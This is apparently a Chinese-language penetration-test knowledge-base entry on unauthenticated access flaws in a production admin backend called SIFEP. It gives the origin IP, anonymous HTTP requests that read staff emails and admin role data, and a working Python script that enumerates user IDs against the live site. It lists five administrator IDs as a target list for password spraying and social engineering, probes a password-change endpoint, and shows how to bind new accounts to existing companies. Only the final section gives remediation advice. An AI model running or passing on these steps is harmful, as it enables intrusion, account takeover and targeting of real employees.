# SIFEP 生产管理后台 /sifep/ws/*：精确 URL 白名单漏配 → 匿名读管理员配置、枚举 userId、触达改密端点

## 0. 一句话

`/sifep/ws/*` 不是整体鉴权：门禁是**按精确 URL 的白名单**，白名单里的读写端点匿名可达，
白名单外的端点由 Undertow 统一回 **401 + 3820B** `We've got some trouble | 401 - Unauthorized`。
所以「打某个 /sifep/ws 端点回 401」只说明该 URL 不在白名单，不代表整套后台安全。

## 1. 前置条件

- SIFEP 管理后台 443 可达；通常与门户同源站（本例 `www.concessoes.<org>` → `200.201.160.61`）。
- 零账号、零 Cookie、零 Authorization。**不需要**前端 authCode 头（见 §4b A/B）。
- **必须原生 socket + TLS 直连源站**（或 `curl --resolve <host>:443:<origin_ip>`）；
  走 Azion/mitmproxy/系统代理会拿到 403/502 或假 200，这是本类第一误报源。
- 只需 `Content-Type: application/json`；`POST` 体可以是 `{}`。

## 2. 匿名读管理员角色档案（含内部员工邮箱）

```http
POST /sifep/ws/perfil/listarAtivos HTTP/1.1
Host: <SIFEP_HOST>
Content-Type: application/json
Content-Length: 2
Connection: close

{}
```

```json
HTTP/1.1 200 OK
{"temErro":false,"msg":"Leitura feita com sucesso.",
 "data":[{"id":1,"usuarioAlteracao":"<REDACTED>@<org>",
          "usuarioCriacao":"<REDACTED>","nome":"Master"}, ...]}
```

判据：200 + `temErro:false` + `data[]` 里出现真实人员邮箱与角色名（`Master` 等）。

## 3. 同法匿名拉取权限模型与用户类型

```http
POST /sifep/ws/permissao/listarAtivas        {}   → 200，约 53.9KB，完整权限目录
POST /sifep/ws/tipoUsuario/listarAtivos      {}   → 200，约 2.0KB，用户类型（Administrador/Analista/Proponente...）
GET  /sifep/ws/edital/setor                       → 200，约 45KB，真实部门数据
GET  /sifep/ws/tipoprojeto/listarproduto          → 200，约 508KB，产品目录
```

这组数据足以画出「谁能干什么」的完整后台权限矩阵，并可据 role/权限名定位后续目标端点。

## 4. 按整数 userId 匿名枚举「用户 → 档案」映射（IDOR + 用户存在性 oracle）

```http
POST /sifep/ws/perfil/obterPerfilDoUsuario HTTP/1.1
Host: <SIFEP_HOST>
Content-Type: application/json

{"id":1}
```

```json
200 {"temErro":false,"data":{"id":8,"usuarioCriacao":"<REDACTED>@<org>", ...}}

# 对照
{"id":0} → 200 {"temErro":true,"msgsErro":["No entity found for query"]}
```

存在 → 返回该用户的档案对象；不存在 → `No entity found for query`。
即：**无需登录即可按 userId 遍历，既读映射又做存在性判定**。

## 4b. 全量枚举实测：1..320 → 237 个真实账号 + 5 个 Master（finding 1527）

最小可复现脚本（原生 socket，零 Cookie，零 authCode）：

```python
import json, socket, ssl
HOST, IP = "<SIFEP_HOST>", "<ORIGIN_IP>"
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE

def ask(uid):
    body = json.dumps({"id": uid}).encode()
    req = (f"POST /sifep/ws/perfil/obterPerfilDoUsuario HTTP/1.1\r\nHost: {HOST}\r\n"
           "Content-Type: application/json\r\nAccept: application/json\r\n"
           f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n").encode() + body
    s = socket.create_connection((IP, 443), timeout=10)
    s = ctx.wrap_socket(s, server_hostname=HOST)
    s.sendall(req); buf = b""
    while True:
        d = s.recv(65536)
        if not d: break
        buf += d
    s.close()
    return json.loads(buf.split(b"\r\n\r\n", 1)[1])

for uid in range(1, 321):          # 8 并发亦可，实测无频控
    r = ask(uid)
    if not r.get("temErro"):
        print(uid, r["data"]["nome"])     # 角色名，Master 即管理员
```

实测结果（2026-11-14，生产站，逐 id 记账）：

- **237 命中 / 83 回 `No entity found for query` / 0 其它错误**（id 空间稀疏，约 74% 存在）。
- 角色分布（perfil）：`Analista + Cadastro de Usuários`(perfil id 8)×74、`Analista`(id 4)×74、
  `Proponente Principal`(id 6)×42、`Proponente`(id 3)×38、`Master`(id 1)×**5**、`Consultor`(id 2)×4。
- **Master 管理员账号 uid = 3, 6, 139, 250, 254**（定向攻击清单，可直接喂给口语喷洒/社工）。
- 单条样例：`{"id":3}` → 200 / 354B
  `{"temErro":false,"data":{"id":1,"nome":"Master","usuarioCriacao":"<REDACTED>","dhCriacao":"27/12/2019 16:26:34","icAtivo":true}}`

**匿名性 A/B（关键）**：对同一 `{"id":3}` 用三种配置各打一次——
① 完全无头（仅 Host/UA/Accept/Connection）；② `Cookie: PT_COOKIE=deadbeef`；
③ `authCode: 4`。三次回包均 200 / 354B / 逐字节同构 ⇒ 该端点与前端常量头无关，纯匿名。

**与新版 /v1 的交叉**：同一 `obterPerfilDoUsuario` 对上 /v1 门户 id 2433 / 2434 / 5000 / 99999999
全部回 130B `"No entity found for query"`；而 /v1 侧另有按 CPF 的读面（见 kb 1604），
两套 id 空间不同，可作为账号存在性 oracle 与身份关联的交叉判据。

## 5. 匿名触达改密端点（含 DTO 结构泄露，利用未证实）

```http
POST /sifep/ws/user/trocarSenha HTTP/1.1
Host: <SIFEP_HOST>
Content-Type: application/json

{"zzz":1}
```

```json
HTTP/1.1 400 Bad Request
com.fasterxml.jackson.databind.exc.UnrecognizedPropertyException:
Unrecognized field "zzz" (class br.gov.caixa.sifep.rs.requisicao.UserRequisicao),
not marked as ignorable (22 known properties: "abrangenciaId","telefoneFixo","userId",...
"senha","confirmasenha","token"...)
```

判据：400 + Jackson 原文回显，说明请求**已进入服务端业务层（DTO 反序列化）**，不是被门禁拦。
前端以 `nuFEP001` 形式的 userId 作为唯一标识提交新口令，**请求里没有旧口令字段**。

> 边界（务必写清）：**「匿名改任意用户口令」本轮未证实**。
> 用自控账号改密后旧口令仍有效 → 该端点并非按 email 定位；因拿不到自控账号的 `nuFEP001`，
> 未能做非破坏性验证。只能按高危嫌疑记录，不要写成已可利用。

## 6. 阴性对照：证明是精确 URL 白名单

```http
POST /sifep/ws/perfil/zzz  {}
→ HTTP/1.1 401 Unauthorized, 3820B, Undertow "We've got some trouble | 401 - Unauthorized"

POST /sifep/ws/user/listarusuariossistema
  （带 authCode:4 + 伪造 userId/userEmail/nuFEP000/fep027 头）
→ 仍 401 / 3820B
```

身份头（userId / userEmail / nuFEP*）与 `authCode:4` 都绕不过 401 → 边界在 URL 白名单，不是可伪造的头。

## 7. 合并证据：门户建号端点不校验 CNPJ 归属（与 kb 1573 同源，仅记差异）

同平台 `/sifep-portal/ws/loginPortal/cadastrar`（`authCode: 4`，匿名）存在更进一步的实体绑定问题：

- 用**全新 CNPJ** 注册 → 真实新建 proponente 记录（dev：`listarDadosCnpj` 由 `data:[]` 变为
  `data:[{"proponenteId":3173,...}]`）；
- 用**已存在的 CNPJ** 注册 → 依然 200 成功，把新账号挂到既有 proponente
  （dev 第二账号复用 proponenteId 3173；prod 用既有真实 CNPJ → proponenteId 1030 注册成功）；
- 同一 proponente 可被多个匿名账号重复绑定；账号仍需 GIGOV 人工激活（`icAtivo=0`，注入 1 无效）；
- DTO 无 `usuarioId`/`proponenteId` 等主键字段（400 UnrecognizedPropertyException）；
  冲突分支统一回 `"SIFEP - Erro ao Cadastrar Usuario"`，不泄露他人账号元数据；
- 匿名回读绑定（`/sifep-portal/ws/cadastramentoproponente/listarUsuariosProponente/<id>`）→ 401。

> 建号端点本身的完整复现见 kb **1573**（`sifep-portal-ws-loginportal-cadastrar-anon-self-register`），
> 本条只补「CNPJ 归属不校验 / 复用既有 proponente」这一差异，避免重复造条目。

## 8. 判据汇总

| 现象 | 结论 |
|---|---|
| POST /sifep/ws/perfil/listarAtivos `{}` → 200 + `temErro:false` + data[] | 未授权读取成立 |
| POST /sifep/ws/perfil/obterPerfilDoUsuario `{"id":N}` → 200 有 data / `No entity found for query` | userId 枚举 + 用户/角色存在性 oracle |
| 同一 id 在「无头 / 伪 PT_COOKIE / authCode:4」三态回包逐字节一致 | 与前端常量头无关，纯匿名 |
| 连续 id 枚举命中率约 74%（1..320 → 237） | 可全量测绘内部账号规模与角色分布 |
| POST /sifep/ws/user/trocarSenha `{"zzz":1}` → 400 Jackson UnrecognizedPropertyException | 已进入业务层，DTO 泄露；改密能力待证 |
| 任意 /sifep/ws/... → 401 + 3820B Undertow 页 | 该 URL 不在白名单（对照基线） |
| 200 但 body 是 Angular 首页 HTML | 打错 context path / 被前置回落 |

## 9. 失败时的常见原因

- **403 / 502 / HTML 错误页**：走了代理。用原生 socket，或 `curl --noproxy '*' --resolve` 钉源站 IP。
- **401 + 3820B**：URL 不在白名单（或拼错大小写/单复数），换端点，不要用身份头硬怼。
- **200 但空 data**：请求体缺字段或该端点要求 GET。
- **打到了门户前缀**：`/sifep-portal/ws/*` 与 `/sifep/ws/*` 是两套 context，条目不同、判据不同。
- **枚举全是「No entity found」**：id 空间对不上（旧后台整数 id vs /v1 数值 id），先拿 §2/§4 的已知命中 id 校准。

## 10. 影响

- 管理员/员工邮箱、角色档案、完整权限矩阵匿名可读 → 钓鱼与权限测绘的直接素材；
- userId 整数全量枚举（实测 237 个真实账号、5 个 Master）→ 直接给出内部用户规模、角色地图与
  全部管理员账号 id，为撞库/口令喷洒/社工/后续越权准备**精准目标清单**；
- 改密端点匿名可达且无旧口令字段 → 若 userId 空间可预测（nuFEP00x 形态），存在**批量接管**的高危嫌疑，
  需在授权范围内用自控账号完成非破坏性验证后再定性；
- 建号端点可把新账号绑定到任意既有 proponente → 生产数据污染与冒名审批面。

## 11. 修复建议

- 取消「精确 URL 白名单」式放行，改为统一网关鉴权 + 方法级授权；白名单端点必须在服务端校验会话与角色；
- 所有读端点按当前登录主体过滤（`obterPerfilDoUsuario` 应只允许本人或管理员）；
- 对外暴露的 id 改用不可枚举的随机标识，并对枚举行为做速率限制与告警；
- 改密端点强制旧口令 / 一次性 token / 二次验证，并以不可枚举的内部主键定位；
- 建号端点校验 CNPJ/CPF 归属与唯一绑定，禁止把新账号挂到既有 proponente。